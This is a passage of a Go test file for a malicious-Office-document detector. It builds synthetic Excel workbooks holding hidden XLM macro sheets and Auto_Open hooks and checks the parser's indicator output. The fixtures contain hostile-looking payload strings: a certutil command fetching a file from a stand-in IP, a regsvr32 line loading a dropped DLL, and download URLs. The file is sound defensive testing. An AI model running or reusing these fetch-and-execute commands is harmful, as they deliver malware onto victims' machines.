		t.Errorf("EventType = %q, want %q", ev.EventType, model.EventOfficeMacro)
	}
	assertExtraEq(t, ev.Extra, "doc_format", "ole2")
	assertExtraEq(t, ev.Extra, "macro_kind", "xlm_macro")
	assertExtraEq(t, ev.Extra, "macro_type", "xlm4")
	assertExtraEq(t, ev.Extra, "has_auto_exec", "true")
	assertExtraEq(t, ev.Extra, "has_execution_sink", "true")
	assertExtraEq(t, ev.Extra, "auto_exec", "Auto_Open")
	assertExtraEq(t, ev.Extra, "auto_exec_hooks", "Auto_Open")
	assertExtraEq(t, ev.Extra, "xlm_sheets", "Macro1")
	assertExtraEq(t, ev.Extra, "xlm_visibility", "very_hidden")
	assertExtraContains(t, ev.Extra, "indicators", "xlm_macro_sheet")
	assertExtraContains(t, ev.Extra, "indicators", "very_hidden_xlm_sheet")
	assertExtraContains(t, ev.Extra, "indicators", "xlm_auto_open")
	assertExtraContains(t, ev.Extra, "indicators", "URLDownloadToFile")
	assertExtraContains(t, ev.Extra, "execution_sinks", "URLDownloadToFile")
	assertExtraContains(t, ev.Extra, "extracted_urls", "https://example.invalid/stage.dll")
	assertExtraContains(t, ev.Extra, "urls", "https://example.invalid/stage.dll")
}

func TestOLE2BIFF8BenignWorkbookEmitsZeroEvents(t *testing.T) {
	var wb bytes.Buffer
	writeBIFFRecord(&wb, biffRecBOF, buildBIFF8BOF(biffVersionBIFF8, 0x0005))
	writeBIFFRecord(&wb, biffRecBOUNDSHEET, buildBIFF8BoundSheet(0x00000100, biffVisVisible, biffSheetTypeWorksheet, "Summary", false))
	writeBIFFRecord(&wb, biffRecBOUNDSHEET, buildBIFF8BoundSheet(0x00000200, biffVisVisible, biffSheetTypeWorksheet, "QuarterlyData", true))
	// Benign built-in Print_Area (0x06) and benign custom defined name.
	writeBIFFRecord(&wb, biffRecNAME, buildBIFF8BuiltinName(0x06, false))
	writeBIFFRecord(&wb, biffRecNAME, buildBIFF8CustomName("TaxRate", false))
	writeBIFFRecord(&wb, biffRecSST, buildBIFF8SST([]string{"Revenue", "Operating Expenses", "Net Income"}))
	writeBIFFRecord(&wb, biffRecLABEL, buildBIFF8Label(0, 0, "Q4 Forecast", false))
	writeBIFFRecord(&wb, biffRecEOF, nil)

	xlsBytes := buildNestedOLE2([]oleNode{
		{name: "Workbook", data: wb.Bytes()},
	})

	p := writeTempFile(t, "benign.xls", xlsBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse(benign.xls) failed: %v", err)
	}
	if len(res.Events) != 0 {
		t.Fatalf("benign.xls emitted %d events, want 0: %+v", len(res.Events), res.Events)
	}
}

func TestOLE2BIFF8XLMVariantsFormulaPtgStrAndMalformedBounds(t *testing.T) {
	// 1. UTF-16LE hidden XLM sheet + UTF-16LE built-in Auto_Open + non-builtin Auto_Close
	//    + FORMULA PtgStr operands followed directly by printable RPN opcode 0x42 ('B').
	var rgce bytes.Buffer
	appendPtgStr := func(s string, utf16le bool) {
		rgce.WriteByte(0x17) // PtgStr
		rgce.WriteByte(byte(len(s)))
		if utf16le {
			rgce.WriteByte(0x01)
			for _, u := range utf16.Encode([]rune(s)) {
				var b [2]byte
				binary.LittleEndian.PutUint16(b[:], u)
				rgce.Write(b[:])
			}
		} else {
			rgce.WriteByte(0x00)
			rgce.WriteString(s)
		}
	}
	appendPtgStr("ShellExecuteA", false)
	rgce.WriteByte(0x42) // PtgFuncVar ('B' in ASCII) immediately after string
	appendPtgStr("http://198.51.100.77/drop.dll", false)
	rgce.WriteByte(0x42)
	appendPtgStr("regsvr32 /s C:\\temp\\drop.dll", true)
	rgce.WriteByte(0x42)

	var wb bytes.Buffer
	writeBIFFRecord(&wb, biffRecBOF, buildBIFF8BOF(biffVersionBIFF8, 0x0005))
	writeBIFFRecord(&wb, biffRecBOUNDSHEET, buildBIFF8BoundSheet(0x00000100, biffVisVisible, biffSheetTypeWorksheet, "Data", false))
	writeBIFFRecord(&wb, biffRecBOUNDSHEET, buildBIFF8BoundSheet(0x00000200, biffVisHidden, biffSheetTypeXLMMacro, "XLMHidden", true))
	writeBIFFRecord(&wb, biffRecNAME, buildBIFF8BuiltinName(0x01, true))
	writeBIFFRecord(&wb, biffRecNAME, buildBIFF8CustomName("Auto_Close", false))
	writeBIFFRecord(&wb, biffRecFORMULA, buildBIFF8Formula(0, 0, rgce.Bytes()))
	writeBIFFRecord(&wb, biffRecLABEL, buildBIFF8Label(1, 0, "certutil -urlcache -f http://198.51.100.77/stage.bin", false))
	writeBIFFRecord(&wb, biffRecEOF, nil)

	xlsBytes := buildNestedOLE2([]oleNode{
		{name: "Workbook", data: wb.Bytes()},
	})
	p := writeTempFile(t, "hidden_xlm.xls", xlsBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse(hidden_xlm.xls) failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "macro_kind", "xlm_macro")
	assertExtraEq(t, ev.Extra, "xlm_sheets", "XLMHidden")
	assertExtraEq(t, ev.Extra, "xlm_visibility", "hidden")
	assertExtraEq(t, ev.Extra, "auto_exec", "Auto_Close,Auto_Open")
	assertExtraContains(t, ev.Extra, "indicators", "xlm_macro_sheet")
	assertExtraContains(t, ev.Extra, "indicators", "hidden_xlm_sheet")
	assertExtraContains(t, ev.Extra, "indicators", "xlm_auto_open")
	assertExtraContains(t, ev.Extra, "indicators", "ShellExecute")
	assertExtraContains(t, ev.Extra, "indicators", "regsvr32")
	assertExtraContains(t, ev.Extra, "indicators", "certutil")
	if strings.Contains(ev.Extra["extracted_urls"], "drop.dllB") {
		t.Errorf("PtgStr URL bled into trailing RPN opcode: %q", ev.Extra["extracted_urls"])
	}
	assertExtraContains(t, ev.Extra, "extracted_urls", "http://198.51.100.77/drop.dll")

	// 2. Truncated/malformed BIFF8 records must never panic.
	var bad bytes.Buffer
	writeBIFFRecord(&bad, biffRecBOF, buildBIFF8BOF(biffVersionBIFF8, 0x0005))
	writeBIFFRecord(&bad, biffRecBOUNDSHEET, []byte{0x00, 0x01, 0x00, 0x00, 0x02})          // < 8 bytes
	writeBIFFRecord(&bad, biffRecBOUNDSHEET, []byte{0, 0, 0, 0, 0x02, 0x01, 0xFF, 0x01})   // cch=255 past payload
	writeBIFFRecord(&bad, biffRecNAME, []byte{0x20, 0x00, 0x00, 0x01})                     // < 15 bytes
	writeBIFFRecord(&bad, biffRecSST, []byte{0x01, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0x00, 0x00, 0xFF, 0x00, 0x01})
	// Trailing truncated record header claiming 0xFFFF bytes.
	bad.Write([]byte{0x85, 0x00, 0xFF, 0xFF, 0x01, 0x02})

	parsed := parseBIFFWorkbook(bad.Bytes())
	if !parsed.isBIFF {
		t.Fatal("expected malformed BIFF8 stream to still be recognized as BIFF")
	}
	if len(parsed.xlmSheets) != 1 || parsed.xlmSheets[0].visibility != "very_hidden" {
		t.Fatalf("expected 1 very_hidden XLM sheet with fallback name, got %+v", parsed.xlmSheets)
	}
}

func writeBIFFRecord(dst *bytes.Buffer, recType uint16, payload []byte) {
	var hdr [4]byte
	binary.LittleEndian.PutUint16(hdr[0:2], recType)
	binary.LittleEndian.PutUint16(hdr[2:4], uint16(len(payload)))
	dst.Write(hdr[:])
	dst.Write(payload)
}

func buildBIFF8BOF(vers, dt uint16) []byte {
	b := make([]byte, 16)
	binary.LittleEndian.PutUint16(b[0:2], vers)
	binary.LittleEndian.PutUint16(b[2:4], dt)
	return b
}

func buildBIFF8BoundSheet(lbPlyPos uint32, hsState, dt byte, name string, utf16le bool) []byte {
	var buf bytes.Buffer
	var hdr [6]byte
	binary.LittleEndian.PutUint32(hdr[0:4], lbPlyPos)
	hdr[4] = hsState & 0x03
	hdr[5] = dt
	buf.Write(hdr[:])
	if utf16le {
		units := utf16.Encode([]rune(name))
		buf.WriteByte(byte(len(units)))
		buf.WriteByte(0x01)
		for _, u := range units {
			var ub [2]byte
			binary.LittleEndian.PutUint16(ub[:], u)
			buf.Write(ub[:])
		}
	} else {
		buf.WriteByte(byte(len(name)))
		buf.WriteByte(0x00)
		buf.WriteString(name)
	}
	return buf.Bytes()
}

func buildBIFF8BuiltinName(code byte, utf16le bool) []byte {
	var buf bytes.Buffer
	hdr := make([]byte, 14)
	binary.LittleEndian.PutUint16(hdr[0:2], 0x0020) // fBuiltin
	hdr[3] = 1                                      // cch = 1
	buf.Write(hdr)
	if utf16le {
		buf.WriteByte(0x01)
		buf.WriteByte(code)
		buf.WriteByte(0x00)
	} else {
		buf.WriteByte(0x00)
		buf.WriteByte(code)
	}
	return buf.Bytes()
}

func buildBIFF8CustomName(name string, utf16le bool) []byte {
	var buf bytes.Buffer
	hdr := make([]byte, 14)
	if utf16le {
		units := utf16.Encode([]rune(name))
		hdr[3] = byte(len(units))
		buf.Write(hdr)
		buf.WriteByte(0x01)
		for _, u := range units {
			var ub [2]byte
			binary.LittleEndian.PutUint16(ub[:], u)
			buf.Write(ub[:])
		}
	} else {
		hdr[3] = byte(len(name))
		buf.Write(hdr)
		buf.WriteByte(0x00)
		buf.WriteString(name)
	}
	return buf.Bytes()
}

func buildBIFF8XLUnicodeString(s string, utf16le bool) []byte {
	var buf bytes.Buffer
	var cch [2]byte
	if utf16le {
		units := utf16.Encode([]rune(s))
		binary.LittleEndian.PutUint16(cch[:], uint16(len(units)))
		buf.Write(cch[:])
		buf.WriteByte(0x01)
		for _, u := range units {
			var ub [2]byte
			binary.LittleEndian.PutUint16(ub[:], u)
			buf.Write(ub[:])
		}
	} else {
		binary.LittleEndian.PutUint16(cch[:], uint16(len(s)))
		buf.Write(cch[:])
		buf.WriteByte(0x00)
		buf.WriteString(s)
	}
	return buf.Bytes()
}

func buildBIFF8SST(strs []string) []byte {
	var buf bytes.Buffer
	var hdr [8]byte
	binary.LittleEndian.PutUint32(hdr[0:4], uint32(len(strs)))
	binary.LittleEndian.PutUint32(hdr[4:8], uint32(len(strs)))
	buf.Write(hdr[:])
	for _, s := range strs {
		buf.Write(buildBIFF8XLUnicodeString(s, false))
	}
	return buf.Bytes()
}

func buildBIFF8Label(row, col uint16, s string, utf16le bool) []byte {
	var buf bytes.Buffer
	var hdr [6]byte
	binary.LittleEndian.PutUint16(hdr[0:2], row)
	binary.LittleEndian.PutUint16(hdr[2:4], col)
	buf.Write(hdr[:])
	buf.Write(buildBIFF8XLUnicodeString(s, utf16le))
	return buf.Bytes()
}

func buildBIFF8Formula(row, col uint16, rgce []byte) []byte {
	hdr := make([]byte, 22)
	binary.LittleEndian.PutUint16(hdr[0:2], row)
	binary.LittleEndian.PutUint16(hdr[2:4], col)
	binary.LittleEndian.PutUint16(hdr[20:22], uint16(len(rgce)))
	return append(hdr, rgce...)
}

// ---------------- Test Helpers ----------------

func writeTempFile(t *testing.T, name string, data []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatalf("write %s: %v", name, err)
	}
	return p
}

func buildZip(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatalf("zip create %s: %v", name, err)
		}
		if _, err := w.Write(content); err != nil {
			t.Fatalf("zip write %s: %v", name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("zip close: %v", err)
	}
	return buf.Bytes()
}

func encodeUTF16LEBase64(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, c := range u {
		binary.LittleEndian.PutUint16(b[i*2:], c)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func buildSyntheticDirStream(moduleName string, textOffset uint32) []byte {
	var raw bytes.Buffer
	writeTLV := func(id uint16, payload []byte) {
		var hdr [6]byte
		binary.LittleEndian.PutUint16(hdr[0:2], id)
		binary.LittleEndian.PutUint32(hdr[2:6], uint32(len(payload)))
		raw.Write(hdr[:])
		raw.Write(payload)
	}
	writeTLV(0x0019, []byte(moduleName))
	writeTLV(0x001A, []byte(moduleName))
	var offBuf [4]byte
	binary.LittleEndian.PutUint32(offBuf[:], textOffset)
	writeTLV(0x0031, offBuf[:])
	writeTLV(0x002B, nil)
	return compressOVBA(raw.Bytes())
}

// oleNode describes a storage (children != nil) or stream (children == nil)
// for building realistic nested v3 OLE2 CFB test containers.
type oleNode struct {
	name     string
	data     []byte
	children []oleNode
}

func buildNestedOLE2(rootChildren []oleNode) []byte {
	const (
		sectorSize        = 512
		miniSectorSize    = 64
		dirEntryBytes     = 128
		miniCutoff        = 4096
		endOfChain        = 0xFFFFFFFE
		freeSect          = 0xFFFFFFFF
		fatSect           = 0xFFFFFFFD
		fatEntriesPerSect = sectorSize / 4
	)

	type flatEntry struct {
		name      string
		objType   byte // 1=storage, 2=stream, 5=root
		child     int32
		right     int32
		startMini uint32
		size      uint64
	}

	var entries []flatEntry
	var mini []byte
	var miniChains [][]uint32
	nextMini := uint32(0)

	entries = append(entries, flatEntry{name: "Root Entry", objType: 5, child: -1, right: -1})

	var addNodes func(nodes []oleNode) int32
	addNodes = func(nodes []oleNode) int32 {
		if len(nodes) == 0 {
			return -1
		}
		idxs := make([]int32, len(nodes))
		for i, n := range nodes {
			idx := int32(len(entries))
			idxs[i] = idx
			if len(n.children) > 0 {
				entries = append(entries, flatEntry{name: n.name, objType: 1, child: -1, right: -1})
				childIdx := addNodes(n.children)
				entries[idx].child = childIdx
			} else {
				start := nextMini
				numMini := (len(n.data) + miniSectorSize - 1) / miniSectorSize
				if numMini == 0 {
					numMini = 1
				}
				chain := make([]uint32, 0, numMini)
				for j := 0; j < numMini; j++ {
					chain = append(chain, nextMini)
					nextMini++
				}
				miniChains = append(miniChains, chain)
				padded := make([]byte, numMini*miniSectorSize)
				copy(padded, n.data)
				mini = append(mini, padded...)
				entries = append(entries, flatEntry{
					name:      n.name,
					objType:   2,
					child:     -1,
					right:     -1,
					startMini: start,
					size:      uint64(len(n.data)),
				})
			}
		}
		for i := 0; i < len(idxs)-1; i++ {
			entries[idxs[i]].right = idxs[i+1]
		}
		return idxs[0]
	}

	entries[0].child = addNodes(rootChildren)
	entries[0].size = uint64(len(mini))

	sectorsFor := func(n int) int {
		if n == 0 {
			return 1
		}
		return (n + sectorSize - 1) / sectorSize
	}

	miniFAT := make([]uint32, nextMini)
	for i := range miniFAT {
		miniFAT[i] = endOfChain
	}
	for _, ch := range miniChains {
		for j := 0; j < len(ch)-1; j++ {
			miniFAT[ch[j]] = ch[j+1]
		}
	}
	miniFATBytes := make([]byte, len(miniFAT)*4)
	for i, v := range miniFAT {
		binary.LittleEndian.PutUint32(miniFATBytes[i*4:], v)
	}

	dirSectors := sectorsFor(len(entries) * dirEntryBytes)
	dir := make([]byte, dirSectors*sectorSize)
	for i := 0; i < len(dir)/dirEntryBytes; i++ {
		e := dir[i*dirEntryBytes:]
		binary.LittleEndian.PutUint32(e[0x44:], 0xFFFFFFFF)
		binary.LittleEndian.PutUint32(e[0x48:], 0xFFFFFFFF)
		binary.LittleEndian.PutUint32(e[0x4C:], 0xFFFFFFFF)
	}
	for idx, fe := range entries {
		e := dir[idx*dirEntryBytes : (idx+1)*dirEntryBytes]
		u := utf16.Encode([]rune(fe.name))
		if len(u) > 31 {
			u = u[:31]
		}
		for i, c := range u {
			binary.LittleEndian.PutUint16(e[i*2:], c)
		}
		binary.LittleEndian.PutUint16(e[0x40:], uint16((len(u)+1)*2))
		e[0x42] = fe.objType
		e[0x43] = 1
		binary.LittleEndian.PutUint32(e[0x44:], 0xFFFFFFFF)
		binary.LittleEndian.PutUint32(e[0x48:], uint32(fe.right))
		binary.LittleEndian.PutUint32(e[0x4C:], uint32(fe.child))
		binary.LittleEndian.PutUint32(e[0x74:], fe.startMini)
		binary.LittleEndian.PutUint64(e[0x78:], fe.size)
	}

	miniSectors := sectorsFor(len(mini))
	miniFATSectors := sectorsFor(len(miniFATBytes))

	miniStart := uint32(0)
	miniFATStart := miniStart + uint32(miniSectors)
	dirStart := miniFATStart + uint32(miniFATSectors)
	fatStart := dirStart + uint32(dirSectors)
	total := int(fatStart) + 1

	fat := make([]uint32, fatEntriesPerSect)
	for i := range fat {
		fat[i] = freeSect
	}
	link := func(start uint32, count int) {
		for i := 0; i < count; i++ {
			if i == count-1 {
				fat[int(start)+i] = endOfChain
			} else {
				fat[int(start)+i] = start + uint32(i) + 1
			}
		}
	}
	link(miniStart, miniSectors)
	link(miniFATStart, miniFATSectors)
	link(dirStart, dirSectors)
	fat[fatStart] = fatSect

	out := make([]byte, sectorSize+total*sectorSize)
	h := out[:sectorSize]
	copy(h[0:8], ole2Magic)
	binary.LittleEndian.PutUint16(h[0x18:], 0x003E)
	binary.LittleEndian.PutUint16(h[0x1A:], 3)
	binary.LittleEndian.PutUint16(h[0x1C:], 0xFFFE)
	binary.LittleEndian.PutUint16(h[0x1E:], 9)
	binary.LittleEndian.PutUint16(h[0x20:], 6)
	binary.LittleEndian.PutUint32(h[0x2C:], 1)
	binary.LittleEndian.PutUint32(h[0x30:], dirStart)
	binary.LittleEndian.PutUint32(h[0x38:], miniCutoff)
	binary.LittleEndian.PutUint32(h[0x3C:], miniFATStart)
	binary.LittleEndian.PutUint32(h[0x40:], uint32(miniFATSectors))
	binary.LittleEndian.PutUint32(h[0x44:], endOfChain)
	binary.LittleEndian.PutUint32(h[0x4C:], fatStart)
	for i := 1; i < 109; i++ {
		binary.LittleEndian.PutUint32(h[0x4C+i*4:], freeSect)
	}

	put := func(startSector uint32, data []byte) {
		copy(out[sectorSize+int(startSector)*sectorSize:], data)
	}
	put(miniStart, mini)
	put(miniFATStart, miniFATBytes)
	put(dirStart, dir)
	fatBytes := make([]byte, sectorSize)
	for i, v := range fat {
		binary.LittleEndian.PutUint32(fatBytes[i*4:], v)
	}
	put(fatStart, fatBytes)
	return out
}

func assertExtraEq(t *testing.T, extra map[string]string, key, want string) {
	t.Helper()
	if got := extra[key]; got != want {
		t.Errorf("Extra[%q] = %q, want %q", key, got, want)
	}
}

func assertExtraContains(t *testing.T, extra map[string]string, key, substr string) {
	t.Helper()
	if got := extra[key]; !strings.Contains(got, substr) {
		t.Errorf("Extra[%q] = %q, want substring %q", key, got, substr)
	}
}
